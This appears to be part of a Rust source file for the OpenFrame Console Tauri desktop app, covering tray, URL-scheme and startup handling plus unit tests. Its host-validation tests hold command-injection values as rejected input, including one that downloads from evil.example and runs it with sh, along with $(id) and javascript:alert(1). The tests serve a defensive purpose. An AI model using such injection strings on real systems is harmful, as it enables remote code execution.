        return;
    };
    // `URL Protocol` is what marks the key as a protocol handler and the command
    // under it is what the shell dispatches to; with either missing, an
    // activation resolves to nothing and is lost in the shell, not here.
    match openframe_common::notify::windows::register_url_scheme(
        URI_SCHEME,
        "OpenFrame Console",
        &exe,
    ) {
        Ok(()) => log::info!("[scheme] {URI_SCHEME} registered"),
        Err(err) => log::warn!(
            "[scheme] {URI_SCHEME} not registered ({err}) — sign-in and toast clicks will not \
             work"
        ),
    }
}

/// Delete the HKCU keys a pre-rename build wrote under its own identity: the
/// `openframe-desktop` scheme, whose `shell\open\command` still names the old
/// exe, and the AppUserModelId key registering that build's toast activator.
///
/// The scheme one is not inert. A toast left in the Action Center from before the
/// rename activates `openframe-desktop://notify`, which the shell resolves to the
/// old binary — so an update lands, and a stale notification still starts the
/// build it replaced. Nothing writes these keys any more, and the old build
/// rewrites them if it does get launched, so this only converges over launches of
/// the renamed build; it is still the difference between a stale toast opening
/// the wrong app once and doing it forever.
///
/// Deletable once no machine still has a pre-rename build on it, alongside
/// `autostart::remove_legacy_registration`.
#[cfg(target_os = "windows")]
fn remove_legacy_url_scheme() {
    use winreg::{enums::*, RegKey};

    let hkcu = RegKey::predef(HKEY_CURRENT_USER);
    for path in [
        r"Software\Classes\openframe-desktop",
        r"Software\Classes\AppUserModelId\com.openframe.desktop",
    ] {
        match hkcu.delete_subkey_all(path) {
            Ok(()) => log::info!("[scheme] removed the legacy key {path}"),
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
            Err(e) => log::warn!("[scheme] could not remove the legacy key {path}: {e}"),
        }
    }
}

fn tray_icon() -> Image<'static> {
    #[cfg(target_os = "macos")]
    {
        Image::from_bytes(include_bytes!("../icons/tray-macos44x44.png")).expect("tray icon")
    }
    #[cfg(not(target_os = "macos"))]
    {
        Image::from_bytes(include_bytes!("../icons/tray-windows32x32.png")).expect("tray icon")
    }
}

fn build_tray(app: &tauri::App) -> tauri::Result<()> {
    let show_i = MenuItem::with_id(app, "show", "Show", true, None::<&str>)?;
    // Built with placeholder flags and then synced, so how a `Status` maps onto
    // the item — checked when enabled, greyed when a policy pins it — is
    // decided in exactly one place. The sync below is what makes it true, and
    // is not redundant with the startup reconcile: that one does not run at all
    // in a debug build.
    let autostart_i = CheckMenuItem::with_id(
        app,
        "autostart",
        "Start at Login",
        true,
        false,
        None::<&str>,
    )?;
    let start_hidden_i = CheckMenuItem::with_id(
        app,
        "start_hidden",
        "Always Start Hidden",
        true,
        false,
        None::<&str>,
    )?;
    let signout_i = MenuItem::with_id(app, "signout", "Sign Out", true, None::<&str>)?;
    let quit_i = MenuItem::with_id(app, "quit", "Quit", true, None::<&str>)?;
    let menu = Menu::with_items(
        app,
        &[&show_i, &autostart_i, &start_hidden_i, &signout_i, &quit_i],
    )?;
    // Held so the webview's toggle moves the same check mark the tray does.
    app.manage(autostart::TrayCheck(autostart_i));
    autostart::sync_tray(app.handle());

    app.manage(autostart::StartHiddenCheck(start_hidden_i));
    autostart::sync_start_hidden_tray(app.handle());

    TrayIconBuilder::new()
        .icon(tray_icon())
        .icon_as_template(cfg!(target_os = "macos"))
        .menu(&menu)
        .show_menu_on_left_click(false)
        .tooltip("OpenFrame")
        .on_tray_icon_event(|tray, event| {
            if let TrayIconEvent::Click {
                button: MouseButton::Left,
                button_state: MouseButtonState::Up,
                ..
            } = event
            {
                raise_or_open_main_window(tray.app_handle());
            }
        })
        .on_menu_event(|app, event| match event.id.as_ref() {
            "show" => raise_or_open_main_window(app),
            "autostart" => autostart::toggle_from_tray(app),
            "start_hidden" => autostart::toggle_start_hidden_from_tray(app),
            "signout" => {
                if let Err(e) = sign_out(app) {
                    log::error!("sign_out failed: {e}");
                }
            }
            "quit" => app.exit(0),
            _ => {}
        })
        .build(app)?;
    Ok(())
}

#[cfg_attr(mobile, tauri::mobile_entry_point)]
pub fn run() {
    tauri::Builder::default()
        .plugin(tauri_plugin_single_instance::init(|app, argv, _cwd| {
            // A browser handing back the OAuth callback, a toast click, or an
            // "Open the app" link reaches the running instance on Windows as a second launch
            // carrying the URI in argv. Anything else is the user re-launching
            // the app — except a COM server launch, which only happens if this
            // instance failed to register the activator, and must not put a
            // window on screen for a press meant to run in the background, and
            // our own login registration (below).
            #[cfg(target_os = "windows")]
            let handled = {
                // Deliver first, decide about the window after: a click only
                // stashes its payload when there is no window to emit at, and
                // this process may well have none — a COM server launch opens
                // none, and it is the one case that must stay windowless. An
                // OAuth callback deliberately does not count as handled: the
                // browser has the focus at that moment, and the app the user is
                // being returned to should come forward.
                handle_scheme_argv(app, &argv);
                windows_activator::is_activation_launch(&argv)
            };
            #[cfg(not(target_os = "windows"))]
            let handled = false;
            // Our own login registration starting a second copy is never the
            // user asking for the app. With Always Start Hidden the copy already
            // running may have come up hidden from a launch that carried no
            // flag, and raising here would put the window on screen at login.
            if !handled && !autostart::has_flag(&argv) {
                raise_or_open_main_window(app);
            }
        }))
        .plugin(
            tauri_plugin_log::Builder::new()
                .targets([
                    tauri_plugin_log::Target::new(tauri_plugin_log::TargetKind::Stdout),
                    tauri_plugin_log::Target::new(tauri_plugin_log::TargetKind::LogDir {
                        file_name: Some("openframe-console".into()),
                    }),
                    tauri_plugin_log::Target::new(tauri_plugin_log::TargetKind::Webview),
                ])
                .level(log::LevelFilter::Info)
                .level_for("async_nats", log::LevelFilter::Warn)
                // The 40KB default rotated away the evidence the first time a
                // token incident needed post-mortem — keep a real window.
                .max_file_size(5_000_000)
                .rotation_strategy(tauri_plugin_log::RotationStrategy::KeepOne)
                .build(),
        )
        .plugin(tauri_plugin_updater::Builder::new().build())
        .manage(AuthState::default())
        .manage(tokens::TokenLifecycle::default())
        .manage(updater::UpdateManager::default())
        .manage(installer::InstallerState::default())
        .manage(download_link::DownloadLinkState::default())
        .manage(playbook_link::PlaybookLinkState::default())
        .invoke_handler(tauri::generate_handler![
            native_auth_start,
            native_auth_cancel,
            native_auth_pending_signup,
            native_auth_complete_signup,
            native_auth_revoke_session,
            native_auth_get_tokens,
            native_auth_refresh_tokens,
            native_auth_set_tokens,
            native_auth_clear_tokens,
            native_auth_set_tenant_host,
            take_pending_notification_click,
            webview_log,
            updater::update_check,
            updater::update_apply_now,
            autostart::autostart_status,
            autostart::autostart_set,
            installer::agent_install_start,
            download_link::take_pending_download_id,
            playbook_link::take_pending_playbook_command
        ])
        .setup(|app| {
            build_tray(app)?;
            #[cfg(target_os = "windows")]
            {
                register_url_scheme();
                remove_legacy_url_scheme();
            }
            tokens::spawn_wake_watch(app.handle().clone());
            tokens::spawn_refresh_loop(app.handle().clone());
            tokens::spawn_gone_watch(app.handle().clone());
            #[cfg(target_os = "macos")]
            macos_wake::observe(app.handle().clone());
            notifications::init(app.handle());
            nats::spawn(app.handle().clone());

            let handle = app.handle().clone();
            match shared_host(&load_config(&handle)) {
                Some(host) => log::info!("shared auth host: {host}"),
                // Nothing to sign in against: discovery, /oauth/* and refresh
                // all live on the shared host. Still open the window so the
                // failure is visible in the UI rather than an empty screen.
                None => log::error!(
                    "no shared auth host — build with OPENFRAME_SHARED_HOST_URL or set \
                     shared_host in config.json; every auth call will fail"
                ),
            }
            // Read before the toast-activation return below, so a request left
            // behind by an update that never landed is cleared rather than
            // sitting in config.json until some later boot honours it. Costs
            // nothing on that path, which opens no window either way.
            let asked_for_a_window = autostart::take_show_window_request(&handle);

            // Cold start from a Windows protocol activation (a toast click, an
            // "Open the app" link, or an OAuth callback that arrived after the
            // app was quit) put the URI in our own argv. Runs before the window
            // exists so a click payload is stashed (the webview pulls it via
            // take_pending_notification_click) instead of being shown early —
            // handle_page_load still owns the reveal, so no unpainted flash.
            // `args_os`, not `args`: the latter panics on non-UTF-8 arguments.
            #[cfg(target_os = "windows")]
            let delivered_a_click = {
                let argv: Vec<String> = std::env::args_os()
                    .filter_map(|arg| arg.into_string().ok())
                    .collect();
                let delivered = handle_scheme_argv(&handle, &argv);
                // COM started this process only to serve a button press, and a
                // press that completes in the background must not put a window
                // on screen for it. Which press it is arrives after setup, so
                // the activator raises the window itself for the ones that need
                // one. The process stays resident afterwards rather than exiting
                // — the same outcome as a macOS relaunch, and it means a press
                // on a stale toast after the user chose Quit brings the app back
                // to the tray.
                if windows_activator::is_activation_launch(&argv) {
                    log::info!("started to serve a toast activation — not opening a window");
                    return Ok(());
                }
                delivered
            };
            // macOS delivers a click on a cold start after setup, through the
            // notification center's delegate, and `show_primary_window` builds
            // the window for it in a headless session.
            #[cfg(not(target_os = "windows"))]
            let delivered_a_click = false;

            // After the toast-activation return above: a COM server launch is
            // transient and has no business rewriting a login registration.
            autostart::reconcile_on_startup(&handle);

            // Started by the OS at login, not by the user — or the user asked
            // for every start to be like one. Everything the app is useful for
            // while closed — notifications, a live session — is already running
            // by this point; the window is the one thing such a start must not
            // put on screen. A toast click that cold-started the app was stashed
            // above for a window that only setup will build, so it wins.
            let at_login = autostart::launched_at_login();
            let headless = !asked_for_a_window
                && !delivered_a_click
                && (at_login || autostart::start_hidden(&handle));
            // Recorded so `show_primary_window` can tell "no window yet" from
            // "no window ever", which argv alone cannot answer.
            autostart::set_headless(headless);
            if headless {
                log::info!(
                    "[autostart] {} — staying in the tray",
                    if at_login {
                        "started at login"
                    } else {
                        "always start hidden is on"
                    }
                );
                #[cfg(target_os = "macos")]
                let _ = handle.set_activation_policy(ActivationPolicy::Accessory);
            }

            updater::spawn_poll_loop(handle.clone());
            let startup_handle = handle.clone();
            tauri::async_runtime::spawn(async move {
                // Runs headless too: a login is the best moment to take an
                // update, and `restart()` re-spawns with our own argv, so the
                // relaunch is still a login start.
                updater::run_startup_update(&startup_handle).await;
                if headless {
                    return;
                }
                if let Err(e) = open_main_window(&startup_handle) {
                    log::error!("failed to open main window, exiting: {e}");
                    startup_handle.exit(1);
                }
            });

            Ok(())
        })
        .on_window_event(|window, event| match event {
            // Close the main window to tray; let child (new-tab) windows close normally.
            WindowEvent::CloseRequested { api, .. } => {
                if window.label() == MAIN_LABEL {
                    api.prevent_close();
                    let _ = window.hide();
                    set_main_presence(window.app_handle(), false);
                    #[cfg(target_os = "macos")]
                    sync_activation_policy(window.app_handle(), MAIN_LABEL);
                }
            }
            // Minimize and restore reach the shell as a resize and nothing else
            // — there is no minimize event on desktop — so presence is read back
            // off the window rather than inferred from the payload. Cheap: both
            // reads are inline Win32 calls on the event-loop thread, and the
            // presence gate drops every resize that is not an edge.
            WindowEvent::Resized(_) if window.label() == MAIN_LABEL => {
                let present =
                    !window.is_minimized().unwrap_or(false) && window.is_visible().unwrap_or(true);
                set_main_presence(window.app_handle(), present);
            }
            // Sign-out destroys and recreates the main window; park clicks from
            // here until the replacement's listener mounts, rather than emitting
            // them at a label that currently has no window.
            WindowEvent::Destroyed if window.label() == MAIN_LABEL => {
                notifications::reset_click_gate(window.app_handle());
                // A new window is a new page, which loads its own data — so it
                // must reveal as a first reveal, not as a return from however
                // long the destroyed one had been in the tray. Clearing the
                // clock is the part `set_main_presence` cannot do for us: for
                // an already-hidden window this is no transition at all.
                clear_main_presence();
            }
            // The main window is already hidden by the time a child is closed,
            // so nothing else would ever take the app back out of the dock.
            #[cfg(target_os = "macos")]
            WindowEvent::Destroyed if window.label() != MAIN_LABEL => {
                sync_activation_policy(window.app_handle(), window.label());
            }
            // The user is looking at the app — clear the unread badge.
            WindowEvent::Focused(true) if window.label() == MAIN_LABEL => {
                notifications::on_main_focused(window.app_handle());
            }
            _ => {}
        })
        .build(tauri::generate_context!())
        .expect("error while building tauri application")
        .run(|app, event| {
            #[cfg(not(target_os = "macos"))]
            let _ = app;
            // A tray app outlives its windows. Tauri asks to exit as soon as the
            // last one is DESTROYED (not hidden), and tray "Sign Out" destroys
            // the main window on purpose to rebuild it signed-out — so the
            // process died there before `reopen_main_window` could put the
            // window back, and the tray went with it. Close-to-tray never hit
            // this: it hides the window, which leaves it in the window list.
            //
            // `code` is what separates the two: only "every window is gone"
            // arrives as None. The tray's Quit (`app.exit(0)`) and the updater's
            // restart both carry one and still go through — and `prevent_exit`
            // is ignored for a restart regardless.
            if let tauri::RunEvent::ExitRequested {
                code: None, api, ..
            } = &event
            {
                api.prevent_exit();
            }
            // Re-opening an app that is already running — from Spotlight, from
            // the Finder, or by clicking its dock icon — reaches a macOS app as
            // `applicationShouldHandleReopen`, never as a second process, so
            // the single-instance handler (which does raise, and is what covers
            // this on Windows) never sees it. Unhandled, all three did nothing
            // at all: the app sat in the tray with its window hidden and the
            // only way back in was the tray icon.
            //
            // Only when nothing is on screen: with a window already visible
            // AppKit brings it forward itself, and stealing that to raise the
            // main window would pull the user off the child window they asked
            // for. `show_primary_window` puts the app back in the dock, so the
            // icon that appears is a working one from then on.
            #[cfg(target_os = "macos")]
            if let tauri::RunEvent::Reopen {
                has_visible_windows: false,
                ..
            } = &event
            {
                raise_or_open_main_window(app);
            }
            // macOS delivers a URL activation as an Apple Event, not in argv —
            // this is the only path an OAuth callback can take to reach a
            // running app there. Raise the window when a login was actually
            // resolved, success or failure: the browser has the focus and the
            // user is being handed back to the app to see the result. A callback
            // nobody was waiting on raises nothing here — Windows is necessarily
            // laxer, since there the same URL arrives as a second process launch
            // and the single-instance handler raises for any relaunch.
            //
            // An "Open the app" link and a playbook one bring the window up as well. Not by building
            // one: a link that started the app arrives before setup has, and
            // setup's own open then reveals it unpainted. `show_primary_window`
            // leaves that to setup, and builds one only where setup never will.
            #[cfg(target_os = "macos")]
            if let tauri::RunEvent::Opened { urls } = &event {
                for url in urls {
                    if handle_scheme_url(app, url.as_str()) {
                        raise_or_open_main_window(app);
                    } else if download_link::handle_url(app, url.as_str())
                        || playbook_link::handle_url(app, url.as_str())
                    {
                        show_primary_window(app);
                    }
                }
            }
        });
}

#[cfg(test)]
mod tests {
    use super::*;

    fn parse(url: &str) -> url::Url {
        url::Url::parse(url).unwrap()
    }

    const SHARED: Option<&str> = Some("https://openframe.ai");

    #[test]
    fn a_tenant_of_the_shared_host_normalizes_to_its_origin() {
        for input in [
            "acme.openframe.ai",
            "https://acme.openframe.ai",
            "https://acme.openframe.ai/",
            " https://ACME.openframe.ai ",
        ] {
            assert_eq!(
                tenant_origin(input, SHARED).as_deref(),
                Ok("https://acme.openframe.ai"),
                "{input}"
            );
        }
        // A pull-request namespace sits a level deeper in the same zone.
        assert!(tenant_origin("https://a.pr-12.openframe.ai", SHARED).is_ok());
        assert!(tenant_origin("https://openframe.ai", SHARED).is_ok());
        assert!(tenant_origin("https://acme.openframe.ai:8443", SHARED).is_ok());
    }

    #[test]
    fn the_auth_alias_of_the_shared_host_has_the_same_tenants() {
        let shared = Some("https://auth.openframe.miami");
        assert!(tenant_origin("https://acme.openframe.miami", shared).is_ok());
        assert!(tenant_origin("https://acme.openframe.ai", shared).is_err());
    }

    #[test]
    fn a_host_outside_the_zone_is_not_a_tenant() {
        for input in [
            "https://evil.example",
            "https://evilopenframe.ai",
            "https://openframe.ai.evil.example",
            "https://acme.openframe.ai.",
            "https://acme.openframe.build",
            "https://127.0.0.1",
        ] {
            assert!(tenant_origin(input, SHARED).is_err(), "{input}");
        }
    }

    /// The agent's install command is written from this host and runs as root.
    #[test]
    fn a_tenant_host_is_nothing_but_a_host_name() {
        for input in [
            "https://x';{curl,-o,a,evil.example};{sh,a};'.openframe.ai",
            "https://$(id).openframe.ai",
            "https://`id`.openframe.ai",
            "https://a;b.openframe.ai",
            "https://a&b.openframe.ai",
            "https://a,b.openframe.ai",
            "https://-flag.openframe.ai",
            "https://.openframe.ai",
            "https://a..openframe.ai",
        ] {
            assert!(tenant_origin(input, SHARED).is_err(), "{input}");
        }
        for input in [
            "https://acme-1.openframe.ai",
            "https://acme_corp.openframe.ai",
            "https://xn--bcher-kva.openframe.ai",
        ] {
            assert!(tenant_origin(input, SHARED).is_ok(), "{input}");
        }
        let refused = tenant_origin("https://a;b.openframe.ai", SHARED).unwrap_err();
        assert!(refused.contains("plain host name"), "{refused}");
    }

    #[test]
    fn a_tenant_host_is_a_bare_https_origin() {
        for input in [
            "http://acme.openframe.ai",
            "https://evil.example@acme.openframe.ai",
            "https://acme.openframe.ai@evil.example",
            "https://user:pass@acme.openframe.ai",
            "https://acme.openframe.ai/path",
            "https://acme.openframe.ai?x=1",
            "https://acme.openframe.ai#x",
            "javascript:alert(1)",
            "",
            "   ",
        ] {
            assert!(tenant_origin(input, SHARED).is_err(), "{input}");
        }
    }

    #[test]
    fn plain_http_is_only_for_a_gateway_on_this_box() {
        let local = Some("http://localhost:8080");
        assert_eq!(
            tenant_origin("http://localhost", local).as_deref(),
            Ok("http://localhost")
        );
        assert!(tenant_origin("http://127.0.0.1:8443", local).is_ok());
        assert!(tenant_origin("http://evil.example", local).is_err());
        assert!(tenant_origin("http://localhost", SHARED).is_err());
    }

    #[test]
    fn no_shared_host_means_no_tenant_host() {
        assert!(tenant_origin("https://acme.openframe.ai", None).is_err());
    }

    #[test]
    fn tickets_are_spent_on_the_shared_host_origin_only() {
        let at = |shared, path| shared_endpoint(shared, path).map(String::from);
        assert_eq!(
            at(SHARED, "/oauth/dev-exchange").as_deref(),
            Ok("https://openframe.ai/oauth/dev-exchange")
        );
        // A path or credentials on the configured host do not travel along.
        assert_eq!(
            at(
                Some("https://x@openframe.ai/base/"),
                "/oauth/login/sso/complete"
            )
            .as_deref(),
            Ok("https://openframe.ai/oauth/login/sso/complete")
        );
        for unusable in [
            None,
            Some(""),
            Some("not a url"),
            Some("file:///etc/passwd"),
        ] {
            assert!(at(unusable, "/oauth/dev-exchange").is_err(), "{unusable:?}");
        }
    }

    #[test]
    fn a_redeemed_session_is_claimed_once_by_its_access_token() {
        let state = AuthState::default();
        let held = || NativeAuthTokens {
            access_token: Some("access".into()),
            refresh_token: Some("refresh".into()),
        };
        let refresh_of =
            |claimed: Option<NativeAuthTokens>| claimed.and_then(|tokens| tokens.refresh_token);
        assert_eq!(refresh_of(state.claim_exchanged(Some("access"))), None);

        assert_eq!(state.hold_session(held()).as_deref(), Ok("access"));
        assert_eq!(refresh_of(state.claim_exchanged(None)), None);
        assert_eq!(refresh_of(state.claim_exchanged(Some("other"))), None);
        assert_eq!(
            refresh_of(state.claim_exchanged(Some("access"))).as_deref(),
            Some("refresh")
        );
        assert_eq!(refresh_of(state.claim_exchanged(Some("access"))), None);
    }

    #[test]
    fn an_exchange_without_an_access_token_holds_nothing() {
        let state = AuthState::default();
        let refresh_only = NativeAuthTokens {
            access_token: None,
            refresh_token: Some("refresh".into()),
        };
        assert!(state.hold_session(refresh_only).is_err());
        assert!(notifications::lock(&state.exchanged).is_none());
    }

    // The signup screen reads the ticket for its identity before the submit spends it, and a
    // rejected submit (a taken domain) is retried with the same ticket.
    #[test]
    fn reading_the_held_signup_ticket_leaves_it_held() {
        let state = AuthState::default();
        assert!(held_signup_ticket(&state).is_err());

        *notifications::lock(&state.signup_ticket) = Some("signup-ticket".into());
        assert_eq!(held_signup_ticket(&state).as_deref(), Ok("signup-ticket"));
        assert_eq!(held_signup_ticket(&state).as_deref(), Ok("signup-ticket"));
        assert_eq!(
            notifications::lock(&state.signup_ticket).as_deref(),
            Some("signup-ticket")
        );
    }

    // The shape `completeShellLogin` in apps/web reads, and nothing else: no
    // ticket, and no refresh token.
    #[test]
    fn the_page_learns_a_login_outcome_without_its_ticket() {
        let json = |outcome| serde_json::to_value(outcome).unwrap();
        assert_eq!(
            json(LoginOutcome::Session {
                access_token: "a".into()
            }),
            serde_json::json!({ "outcome": "session", "accessToken": "a" })
        );
        assert_eq!(
            json(LoginOutcome::Signup),
            serde_json::json!({ "outcome": "signup" })
        );
        assert_eq!(
            json(LoginOutcome::Error {
                code: "USER_CANCELED".into()
            }),
            serde_json::json!({ "outcome": "error", "code": "USER_CANCELED" })
        );
    }

    #[test]
    fn a_pending_identity_reaches_the_page_in_the_shape_it_reads() {
        let identity: PendingSignupIdentity = serde_json::from_str(
            r#"{"email":"a@b.c","firstName":null,"provider":"google","extra":1}"#,
        )
        .unwrap();
        assert_eq!(
            serde_json::to_value(identity).unwrap(),
            serde_json::json!({
                "email": "a@b.c", "firstName": null, "lastName": null, "provider": "google"
            })
        );
        assert!(serde_json::from_str::<PendingSignupIdentity>(r#"{"provider":"google"}"#).is_err());
    }

    /// A command missing from the manifest is refused at runtime, with nothing at
    /// build time to say so.
    #[test]
    fn every_command_is_declared_in_the_acl_manifest() {
        let lib = include_str!("lib.rs");
        let start = lib.find("generate_handler![").unwrap() + "generate_handler![".len();
        let handlers = &lib[start..start + lib[start..].find(']').unwrap()];
        let manifest = include_str!("../build.rs");
        let mut count = 0;
        for handler in handlers.split(',').map(str::trim).filter(|h| !h.is_empty()) {
            let command = handler.rsplit("::").next().unwrap();
            assert!(
                manifest.contains(&format!("\"{command}\"")),
                "{command} is not in build.rs"
            );
            count += 1;
        }
        assert!(count > 10, "parsed only {count} commands");
    }

    /// A hash or a nonce in a directive makes browsers ignore `'unsafe-inline'` there,
    /// and then every inline script of the export is blocked: a blank page. So Tauri
    /// must not touch `script-src` while it admits inline script.
    #[test]
    fn the_csp_admits_no_remote_script_and_tauri_leaves_it_alone() {
        let conf: serde_json::Value =
            serde_json::from_str(include_str!("../tauri.conf.json")).unwrap();
        let security = &conf["app"]["security"];
        for csp in [&security["csp"], &security["devCsp"]] {
            let script_src = csp["script-src"].as_str().unwrap();
            assert!(script_src.contains("'unsafe-inline'"), "{script_src}");
            assert!(!script_src.contains("'unsafe-eval'"), "{script_src}");
            assert!(
                !script_src
                    .split_whitespace()
                    .any(|source| source == "https:"),
                "{script_src}"
            );
            // No third-party tag loads in the app (CU-17tkuw6abhg): an inline script can
            // call this shell's commands, so the page runs only the bundle's own code.
            assert!(
                !script_src
                    .split_whitespace()
                    .any(|source| source.starts_with("https://")),
                "{script_src}"
            );
        }
        let untouched = security["dangerousDisableAssetCspModification"]
            .as_array()
            .unwrap();
        for directive in ["script-src", "style-src"] {
            assert!(
                untouched.contains(&serde_json::json!(directive)),
                "{directive}"
            );
        }
    }

    /// `devCsp` is `csp` plus loopback, so a source added to one alone cannot work in
    /// dev and be blocked in a release.
    #[test]
    fn the_dev_csp_differs_from_the_release_one_only_by_loopback() {
        let conf: serde_json::Value =
            serde_json::from_str(include_str!("../tauri.conf.json")).unwrap();
        let (csp, dev) = (
            conf["app"]["security"]["csp"].as_object().unwrap(),
            conf["app"]["security"]["devCsp"].as_object().unwrap(),
        );
        assert_eq!(csp.len(), dev.len());
        for (directive, sources) in csp {
            let sources: Vec<&str> = sources.as_str().unwrap().split_whitespace().collect();
            let dev_sources: Vec<&str> = dev[directive]
                .as_str()
                .unwrap()
                .split_whitespace()
                .collect();
            for source in &sources {
                assert!(dev_sources.contains(source), "{directive}: {source}");
            }
            for source in dev_sources.iter().filter(|s| !sources.contains(s)) {
                let host = source
                    .split("://")
                    .nth(1)
                    .and_then(|rest| rest.split(':').next());
                assert!(host.is_some_and(is_loopback_host), "{directive}: {source}");
            }
        }
    }

    /// What the page can reach is the capability, not the handler list.
    #[test]
    fn the_capability_has_no_broad_grant() {
        let capability: serde_json::Value =
            serde_json::from_str(include_str!("../capabilities/main.json")).unwrap();
        let granted: Vec<&str> = capability["permissions"]
            .as_array()
            .unwrap()
            .iter()
            .map(|p| p.as_str().unwrap())
            .collect();
        for present in ["allow-agent-install-start", "allow-native-auth-get-tokens"] {
            assert!(granted.contains(&present), "{present}");
        }
        for absent in [
            "core:default",
            "updater:default",
            "core:event:allow-emit",
            "allow-autostart-set",
            "allow-autostart-status",
        ] {
            assert!(!granted.contains(&absent), "{absent}");
        }
    }

    // "Open Fae" hands openframe-chat:// to the OS, an email address mailto:; any
    // other non-web scheme stays blocked, this app's own included.
    #[test]
    fn only_fae_and_mail_links_are_app_links() {
        assert!(is_app_link(&parse("mailto:kai@acme.test?subject=Hi")));
        assert!(is_app_link(&parse("openframe-chat://open")));
        assert!(!is_app_link(&parse("openframe-console://auth?devTicket=x")));
        assert!(!is_app_link(&parse("file:///etc/passwd")));
        assert!(!is_app_link(&parse("https://openframe.ai")));
    }

    // The callback the gateway sends when it honours the requested redirect
    // (`openframe.gateway.redirect.allowed-uris`): a non-special URL still
    // parses, the host is `auth`, and the ticket is in its query.
    #[test]
    fn scheme_callback_is_recognised_and_carries_the_ticket() {
        let url = parse("openframe-console://auth?devTicket=abc123");
        assert!(is_auth_callback(&url));
        assert_eq!(
            callback_outcome(&url),
            Some(CallbackOutcome::SessionTicket("abc123".into()))
        );
    }

    // The gateway appends the ticket with `&` when the redirect already has a
    // query (OAuthBffController), so the parse must survive both separators.
    #[test]
    fn ticket_is_found_after_an_existing_query() {
        assert_eq!(
            callback_outcome(&parse("openframe-console://auth?state=x&devTicket=abc123")),
            Some(CallbackOutcome::SessionTicket("abc123".into()))
        );
    }

    // The app's Cancel ends the waiting login with the code the frontend keeps
    // quiet, and a second press with nothing waiting is a no-op, not an error.
    #[test]
    fn cancel_ends_the_waiting_login_as_user_canceled() {
        let state = AuthState::default();
        let (tx, mut rx) = tokio::sync::oneshot::channel();
        *notifications::lock(&state.pending_login) = Some(tx);

        assert!(cancel_pending_login(&state));
        assert_eq!(rx.try_recv().unwrap(), Err(USER_CANCELED_ERROR.to_string()));
        assert!(!cancel_pending_login(&state));
    }

    // An identity with no account yet, and a sign-in the user backed out of,
    // are results the frontend acts on (its signup screen; a quiet cancel), not
    // failures — failing them here would put a "Login Failed" toast over both.
    #[test]
    fn signup_and_outcome_callbacks_are_results() {
        assert_eq!(
            callback_outcome(&parse("openframe-console://auth?signupTicket=s-1")),
            Some(CallbackOutcome::SignupTicket("s-1".into()))
        );
        assert_eq!(
            callback_outcome(&parse("openframe-console://auth?error=USER_CANCELED")),
            Some(CallbackOutcome::Error("USER_CANCELED".into()))
        );
    }

    // The order the page read a callback in when it held the URL: an identity
    // with no account outranks a code, and a code outranks a session ticket.
    #[test]
    fn a_callback_carrying_several_outcomes_reads_as_the_page_read_it() {
        assert_eq!(
            callback_outcome(&parse(
                "openframe-console://auth?devTicket=d&error=E&signupTicket=s"
            )),
            Some(CallbackOutcome::SignupTicket("s".into()))
        );
        assert_eq!(
            callback_outcome(&parse("openframe-console://auth?devTicket=d&error=E")),
            Some(CallbackOutcome::Error("E".into()))
        );
    }

    // Ends the login as a failure rather than hanging: the gateway puts an
    // outcome on every authMobile callback, so one without means the flow never
    // reached the BFF callback.
    #[test]
    fn scheme_callback_without_an_outcome_is_still_a_callback() {
        let url = parse("openframe-console://auth");
        assert!(is_auth_callback(&url));
        assert_eq!(callback_outcome(&url), None);
        assert_eq!(
            callback_outcome(&parse("openframe-console://auth?state=x")),
            None
        );
        assert_eq!(
            callback_outcome(&parse("openframe-console://auth?devTicket=")),
            None
        );
    }

    // What a gateway that does not allow-list our redirect does with it: the
    // ticket lands on the tenant root, in the user's browser, where this process
    // cannot see it. Not a callback — the old login window could read this, the
    // browser flow cannot, and pretending otherwise would be a lie.
    #[test]
    fn https_tenant_landing_is_not_a_callback() {
        assert!(!is_auth_callback(&parse(
            "https://acme.openframe.example/?devTicket=abc123"
        )));
    }

    // Our scheme, but not the login route — a toast URI shape, or anything else
    // we may answer on later.
    #[test]
    fn other_hosts_on_our_scheme_are_not_callbacks() {
        assert!(!is_auth_callback(&parse(
            "openframe-console://notify?payload=%7B%7D"
        )));
    }

    // `Url::parse` normalises the scheme but not an opaque host, so the host
    // needs its own case-insensitive compare to survive a callback that comes
    // back shouting.
    #[test]
    fn the_callback_host_is_matched_regardless_of_case() {
        assert!(is_auth_callback(&parse(
            "openframe-console://AUTH?devTicket=abc123"
        )));
    }

    // The macOS half of the scheme registration lives in a plist the compiler
    // never reads, so nothing but this test would notice it drifting away from
    // URI_SCHEME — and the way it fails is silent: the OS simply hands the
    // callback to nobody and sign-in hangs until it times out.
    #[test]
    fn the_bundle_plist_registers_the_scheme_we_answer_on() {
        let plist = include_str!("../Info.plist");
        assert!(
            plist.contains(&format!("<string>{URI_SCHEME}</string>")),
            "Info.plist does not register {URI_SCHEME} in CFBundleURLSchemes"
        );
    }

    // `/` is the sealed system snapshot, mounted read-only like a translocated
    // copy or a disk image; the temp dir is on the writable Data volume, with
    // /Applications.
    #[cfg(target_os = "macos")]
    #[test]
    fn a_read_only_mount_is_told_apart_from_where_an_app_is_installed() {
        assert!(on_read_only_mount(std::path::Path::new("/")));
        assert!(!on_read_only_mount(&std::env::temp_dir()));
        assert!(!on_read_only_mount(std::path::Path::new("/Applications")));
        assert!(!on_read_only_mount(std::path::Path::new("/no/such/path")));
    }

    const BUILT_FOR: Option<&str> = Some("https://openframe.ai");
    const KEY: Option<&str> = Some("phc_test");

    #[test]
    fn an_install_on_the_host_it_was_built_for_gets_the_analytics_key() {
        assert_eq!(analytics_setting(BUILT_FOR, BUILT_FOR, KEY), "phc_test");
        for spelling in ["https://openframe.ai/", "HTTPS://OpenFrame.AI:443"] {
            assert_eq!(
                analytics_setting(Some(spelling), BUILT_FOR, KEY),
                "phc_test",
                "{spelling}"
            );
        }
    }

    #[test]
    fn an_install_pointed_at_another_environment_gets_no_analytics_key() {
        for host in [
            "https://openframe.miami",
            "https://qa.openframe.build",
            "https://dev.openframe.build",
            "https://openframe.ai.example.com",
        ] {
            assert_eq!(analytics_setting(Some(host), BUILT_FOR, KEY), "", "{host}");
        }
    }

    // A push build (0.0.0-dev.N) is compiled without the key: release.yml passes
    // it to releases only, so this is the case those builds take.
    #[test]
    fn a_build_without_a_key_or_a_host_injects_nothing() {
        assert_eq!(analytics_setting(BUILT_FOR, BUILT_FOR, None), "");
        assert_eq!(analytics_setting(BUILT_FOR, BUILT_FOR, Some("")), "");
        assert_eq!(analytics_setting(BUILT_FOR, None, KEY), "");
        assert_eq!(analytics_setting(None, BUILT_FOR, KEY), "");
    }
}
